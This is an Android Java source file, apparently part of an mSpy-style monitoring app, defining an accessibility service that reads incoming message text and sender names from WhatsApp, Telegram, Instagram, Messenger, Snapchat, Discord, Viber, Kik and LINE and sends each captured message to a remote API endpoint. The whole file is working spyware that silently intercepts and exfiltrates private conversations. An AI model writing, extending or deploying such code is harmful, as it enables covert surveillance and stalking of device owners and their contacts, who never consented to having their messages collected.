package com.mspy.collector.services;

import android.accessibilityservice.AccessibilityService;
import android.view.accessibility.AccessibilityEvent;
import com.google.gson.JsonObject;
import com.mspy.collector.api.ApiClient;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;

public class AccessibilityCollectorService extends AccessibilityService {
    private ApiClient apiClient;
    private final ExecutorService executor = Executors.newSingleThreadExecutor();
    
    private static final String[] MONITORED_PACKAGES = {
        "com.whatsapp",
        "org.telegram.messenger",
        "com.instagram.android",
        "com.facebook.orca",
        "com.snapchat.android",
        "com.discord",
        "com.viber.voip",
        "kik.android",
        "jp.naver.line.android",
    };
    
    @Override
    public void onServiceConnected() {
        super.onServiceConnected();
        apiClient = new ApiClient(this);
    }
    
    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        if (event == null || event.getPackageName() == null) return;
        
        String pkg = event.getPackageName().toString();
        if (!isMonitored(pkg)) return;
        
        if (event.getEventType() == AccessibilityEvent.TYPE_NOTIFICATION_STATE_CHANGED ||
            event.getEventType() == AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED) {
            
            if (event.getText().isEmpty()) return;
            
            String messageText = null;
            for (CharSequence t : event.getText()) {
                if (t != null && !t.toString().trim().isEmpty()) {
                    String str = t.toString().trim();
                    if (!str.equals("Online") && !str.contains("visto por último") && !str.equals("digitando...") && !str.equals("WhatsApp")) {
                        messageText = str;
                        break;
                    }
                }
            }
            
            if (messageText == null || messageText.isEmpty()) return;
            
            String sender = extractSender(event);
            
            JsonObject payload = new JsonObject();
            payload.addProperty("app_name", appName(pkg));
            payload.addProperty("package_name", pkg);
            payload.addProperty("contact_name", sender);
            payload.addProperty("sender", sender);
            payload.addProperty("text_content", messageText);
            payload.addProperty("timestamp", System.currentTimeMillis());
            
            android.util.Log.d("MSPY", "Capturada mensagem de " + appName(pkg) + " (" + sender + "): " + messageText);
            
            executor.execute(() -> apiClient.sendData("/data/apps", payload));
        }
    }
    
    private String extractSender(AccessibilityEvent event) {
        if (event == null) return "Desconhecido";
        
        if (!event.getText().isEmpty() && event.getText().size() > 1) {
            CharSequence first = event.getText().get(0);
            if (first != null && !first.toString().trim().isEmpty()) {
                return first.toString().trim();
            }
        }
        
        android.view.accessibility.AccessibilityNodeInfo root = getRootInActiveWindow();
        if (root != null) {
            try {
                java.util.List<android.view.accessibility.AccessibilityNodeInfo> nodes =
                        root.findAccessibilityNodeInfosByViewId("com.whatsapp:id/conversation_contact_name");
                if (nodes != null && !nodes.isEmpty()) {
                    CharSequence contactText = nodes.get(0).getText();
                    if (contactText != null && !contactText.toString().trim().isEmpty()) {
                        return contactText.toString().trim();
                    }
                }
            } catch (Exception ignored) {
            }
        }
        
        return "Desconhecido";
    }
    
    private boolean isMonitored(String pkg) {
        for (String p : MONITORED_PACKAGES) {
            if (p.equals(pkg)) return true;
        }
        return false;
    }
    
    private String appName(String pkg) {
        switch (pkg) {
            case "com.whatsapp": return "WhatsApp";
            case "org.telegram.messenger": return "Telegram";
            case "com.instagram.android": return "Instagram";
            case "com.facebook.orca": return "Facebook";
            case "com.snapchat.android": return "Snapchat";
            case "com.discord": return "Discord";
            case "com.viber.voip": return "Viber";
            case "kik.android": return "KiK";
            case "jp.naver.line.android": return "LINE";
            default: return pkg;
        }
    }
    
    @Override
    public void onInterrupt() {}

    @Override
    public void onDestroy() {
        if (executor != null && !executor.isShutdown()) {
            executor.shutdown();
        }
        super.onDestroy();
    }
}
